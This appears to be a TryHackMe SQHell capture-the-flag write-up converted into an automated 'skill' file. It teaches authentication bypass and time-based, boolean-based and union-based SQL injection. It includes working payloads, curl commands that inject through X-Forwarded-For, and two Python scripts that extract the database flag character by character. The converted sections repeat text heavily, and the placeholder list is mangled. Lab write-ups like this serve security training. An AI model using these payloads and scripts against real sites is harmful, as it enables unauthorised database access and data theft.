---
id: challenge-sqhell-89dda6
name: SQHell
description: Welcome to my another writeup! In this TryHackMe SQHell room, you'll learn: time-based, boolean-based and union-based SQL injection, SQL inception, authentication bypass! Without further ado, let's dive in. Try and find all the flags in the SQL Injections Difficulty: Medium Overall difficulty for me: Hard
category: web
triggers: [sqhell, sql_injection, tryhackme]
tools: [curl, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-be3a1ff8e38c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# SQHell

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-be3a1ff8e38c.json` (`TECH-A902BC0F3C45B5B4`)
**Source validation:** `imported`

## When to use

- SQHell
- sql_injection
- TryHackMe

## Steps

### 1. Introduction:

Welcome to my another writeup! In this TryHackMe SQHell room, you'll learn: time-based, boolean-based and union-based SQL injection, SQL inception, authentication bypass! Without further ado, let's dive in. Try and find all the flags in the SQL Injections Difficulty: Medium Overall difficulty for me: Hard Documented artifact: Give the machine a minute to boot and then connect to http:// There are 5 flags to find but you have to defeat the different SQL injection types. **Hint:** Unless displayed on the page the flags are stored in the flag table in the flag column.

### 2. Flag 1 - Authentication Bypass

In the home page, we can see that there is a login page: Now, we can try to do authentication bypass via SQL injection. Simply type ' OR 1=1-- - and type any password to bypass it. Now, this SQL statement will become: Let's break it down: ' means we're escaping the string OR 1=1 means we want the query returns True means we want to commented out the rest of the query We bypassed the login page!! Documented artifact: SELECT username, password FROM user_table WHERE username=''' OR 1=1-- - AND password=<REDACTED_SECRET>

### 3. Flag 2 - Time-Based SQL Injection

In the Terms and Conditions page, we can see that the web server will log our IP address. A common way to log a client IP is to adding a HTTP header to the web request, such as: X-Forwarded-For: X-Originating-IP: X-Remote-IP: X-Remote-Addr: X-Forwarded-Host: In this example, it may vulnerable to time-based SQL injection! I'll use a time-based SQL injection payload from payloadbox: This payload indeed slept for 5 seconds! Now, we need to find the database name, table names and column names. Also, Documented artifact: 1 and (select sleep(10) from users where SUBSTR(table_name,1,1) = 'A')#

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl -vv -H "X-Forwarded-For: 127.0.0.1' AND (SELECT * FROM (SELECT(SLEEP(5)))bAKL)-- -" http://$RHOSTS/terms-and-conditions ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# python3 time-based-sqli.py -h usage: time-based-sqli.py [-h] [-i IP] A simple python script to automate time-based SQL injection for TryHackMe's SQHell room, Flag 2. options: -h, --help show this help message and 

### 4. Flag 2 - Time-Based SQL Injection (command 2)

In the Terms and Conditions page, we can see that the web server will log our IP address. A common way to log a client IP is to adding a HTTP header to the web request, such as: X-Forwarded-For: X-Originating-IP: X-Remote-IP: X-Remote-Addr: X-Forwarded-Host: In this example, it may vulnerable to time-based SQL injection! I'll use a time-based SQL injection payload from payloadbox: This payload indeed slept for 5 seconds! Now, we need to find the database name, table names and column names. Also, Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl -vv -H "X-Forwarded-For: 127.0.0.1' and (select sleep(5) from flag where SUBSTR(flag,1,1) = 'T')--

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl -vv -H "X-Forwarded-For: 127.0.0.1' AND (SELECT * FROM (SELECT(SLEEP(5)))bAKL)-- -" http://$RHOSTS/terms-and-conditions ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# python3 time-based-sqli.py -h usage: time-based-sqli.py [-h] [-i IP] A simple python script to automate time-based SQL injection for TryHackMe's SQHell room, Flag 2. options: -h, --help show this help message and 

### 5. Flag 2 - Time-Based SQL Injection (command 3)

In the Terms and Conditions page, we can see that the web server will log our IP address. A common way to log a client IP is to adding a HTTP header to the web request, such as: X-Forwarded-For: X-Originating-IP: X-Remote-IP: X-Remote-Addr: X-Forwarded-Host: In this example, it may vulnerable to time-based SQL injection! I'll use a time-based SQL injection payload from payloadbox: This payload indeed slept for 5 seconds! Now, we need to find the database name, table names and column names. Also,

```python
#!/usr/bin/env python3

import requests
import string
import time
import argparse

parser = argparse.ArgumentParser(description='A simple python script to automate time-based SQL injection for TryHackMe\'s SQHell room, Flag 2.')
parser.add_argument('-i', '--ip', help='The target IP or domain')
args = parser.parse_args()

url = f'http://{args.ip}/terms-and-conditions'
# From A-Z, 0-9, {}:
char = string.ascii_uppercase + string.digits + '{' + '}' + ':'
flag = ''
counter = 1

while True:
	for characters in char:
		header = {'X-Forwarded-For': f"'and (select sleep(3) from flag where SUBSTR(flag,{counter},1) = '{characters}')-- -"}

		start_time = int(time.time())
		requests.get(url, headers=header)
		end_time = int(time.time())

		if end_time - start_time >= 3:
			counter += 1
			flag += ''.join(characters)

			# Clean previous line
			print('\r', end='')
			print(f'Flag2 is: {flag}', end='')
			break

	if len(flag) >= 43:
		exit()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl -vv -H "X-Forwarded-For: 127.0.0.1' AND (SELECT * FROM (SELECT(SLEEP(5)))bAKL)-- -" http://$RHOSTS/terms-and-conditions ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# python3 time-based-sqli.py -h usage: time-based-sqli.py [-h] [-i IP] A simple python script to automate time-based SQL injection for TryHackMe's SQHell room, Flag 2. options: -h, --help show this help message and 

### 6. Flag 3 - Boolean-Based SQL Injection

In the register page, there is a javascript function that checking the username is available or not: View-Source: Let's break down this javascript: Takes the username as input Get the username in JSON format from /register/user-check?username={username} If the response is available, shows Username available if the response is NOT available, shows Username already taken Then, we can go to that page to see what is it: Hmm... It seems like it's a boolean-based SQL injection. What this payload does Documented artifact: $('input[name="username"]').keyup(function(){ $('.userstatus').html(''); let username = $(this).val(); $.getJSON('/register/user-check?username='+ username,function(resp){ if( resp.available ){ $('.userstatus').css('color','#80c13d'); $('.userstatus').html('Username available'); }else{ $('.userstatus').css('color','#F00'); $('.userstatus').html('Username already taken'); } }); });

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl http://$RHOSTS/register/user-check?username=fake_user {"available":true} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl http://$RHOSTS/register/user-check?username=admin {"available":false} ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# python3 boolean-based-sqli.py -h usage: boolean-based-sqli.py [-h] [-i IP] A simple python script to automate boolean-based SQL injection for

### 7. Flag 3 - Boolean-Based SQL Injection (command 2)

In the register page, there is a javascript function that checking the username is available or not: View-Source: Let's break down this javascript: Takes the username as input Get the username in JSON format from /register/user-check?username={username} If the response is available, shows Username available if the response is NOT available, shows Username already taken Then, we can go to that page to see what is it: Hmm... It seems like it's a boolean-based SQL injection. What this payload does Documented artifact: admin' AND (substr((SELECT flag FROM flag LIMIT 0,1),1,1)) = 'T'-- -

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl http://$RHOSTS/register/user-check?username=fake_user {"available":true} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl http://$RHOSTS/register/user-check?username=admin {"available":false} ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# python3 boolean-based-sqli.py -h usage: boolean-based-sqli.py [-h] [-i IP] A simple python script to automate boolean-based SQL injection for

### 8. Flag 3 - Boolean-Based SQL Injection (command 3)

In the register page, there is a javascript function that checking the username is available or not: View-Source: Let's break down this javascript: Takes the username as input Get the username in JSON format from /register/user-check?username={username} If the response is available, shows Username available if the response is NOT available, shows Username already taken Then, we can go to that page to see what is it: Hmm... It seems like it's a boolean-based SQL injection. What this payload does

```python
#!/usr/bin/env python3

import requests
import string
import argparse

parser = argparse.ArgumentParser(description='A simple python script to automate boolean-based SQL injection for TryHackMe\'s SQHell room, Flag 3.')
parser.add_argument('-i', '--ip', help='The target IP or domain')
args = parser.parse_args()

# From A-Z, 0-9, {}:
char = string.ascii_uppercase + string.digits + '{' + '}' + ':'
flag = ''
counter = 1

while True:
	for characters in char:
		url = f"http://{args.ip}/register/user-check?username=admin' AND (substr((SELECT flag FROM flag LIMIT 0,1),{counter},1)) = '{characters}'-- -"
		r = requests.get(url)

		# If the GET request content contains 'false', then do:
		if 'false' in r.text:
			counter += 1
			flag += ''.join(characters)
			
			# Clear previous line
			print('\r', end='')
			print(f'[+] Flag3 is: {flag}', end='')
			break

	if len(flag) >= 43:
		exit()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl http://$RHOSTS/register/user-check?username=fake_user {"available":true} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# curl http://$RHOSTS/register/user-check?username=admin {"available":false} ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/SQHell] └─# python3 boolean-based-sqli.py -h usage: boolean-based-sqli.py [-h] [-i IP] A simple python script to automate boolean-based SQL injection for

### 9. Flag 4 - SQL Inception

In the home page, we can also see that there is an admin user: The GET parameter id, may vulnerable to SQL injection!! When we typed id=0, it shows that the SQL query can't fetch user id 0, as this user id doesn't exist: However, when I type 0 ' OR 1=1-- - It returns user id 1 details! Which means it's vulnerable to SQL injection!! Let's test for UNION based SQL injection: We can see that the Posts doesn't have value 3. According to pentestmonkey MySQL injection cheat sheet, we can enumerate the Documented artifact: 0 UNION ALL SELECT version(),NULL,NULL-- -

**Expected:** returns user id 1 details! Which means it's vulnerable to SQL injection!! Let's test for UNION based SQL injection: We can see that the Posts doesn't have value 3.

### 10. Flag 4 - SQL Inception (command 2)

In the home page, we can also see that there is an admin user: The GET parameter id, may vulnerable to SQL injection!! When we typed id=0, it shows that the SQL query can't fetch user id 0, as this user id doesn't exist: However, when I type 0 ' OR 1=1-- - It returns user id 1 details! Which means it's vulnerable to SQL injection!! Let's test for UNION based SQL injection: We can see that the Posts doesn't have value 3. According to pentestmonkey MySQL injection cheat sheet, we can enumerate the Documented artifact: 0 UNION ALL SELECT concat(schema_name),NULL,NULL FROM information_schema.schemata-- -

**Expected:** returns user id 1 details! Which means it's vulnerable to SQL injection!! Let's test for UNION based SQL injection: We can see that the Posts doesn't have value 3.

### 11. Flag 4 - SQL Inception (command 3)

In the home page, we can also see that there is an admin user: The GET parameter id, may vulnerable to SQL injection!! When we typed id=0, it shows that the SQL query can't fetch user id 0, as this user id doesn't exist: However, when I type 0 ' OR 1=1-- - It returns user id 1 details! Which means it's vulnerable to SQL injection!! Let's test for UNION based SQL injection: We can see that the Posts doesn't have value 3. According to pentestmonkey MySQL injection cheat sheet, we can enumerate the Documented artifact: 0 UNION ALL SELECT 1,2,3 FROM information_schema.tables WHERE table_schema=database()-- -

**Expected:** returns user id 1 details! Which means it's vulnerable to SQL injection!! Let's test for UNION based SQL injection: We can see that the Posts doesn't have value 3.

### 12. Flag 5 - Union-Based SQL Injection

In the home page, the Read More page looks like is vulnerable to SQL injection! Let's test for Union-based SQL injection! It's vulnerable to Union-based SQL injection! Let's do enumeration! Enumerating current database name: Database name: sqhell_5 Flag 5: That's it! We found the final flag! Documented artifact: 0 UNION ALL SELECT 1,2,3,4-- -

## Placeholders to review

`SUBSTR`, `AND`, `SELECT`, `FROM`, `LIMIT`, `GET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
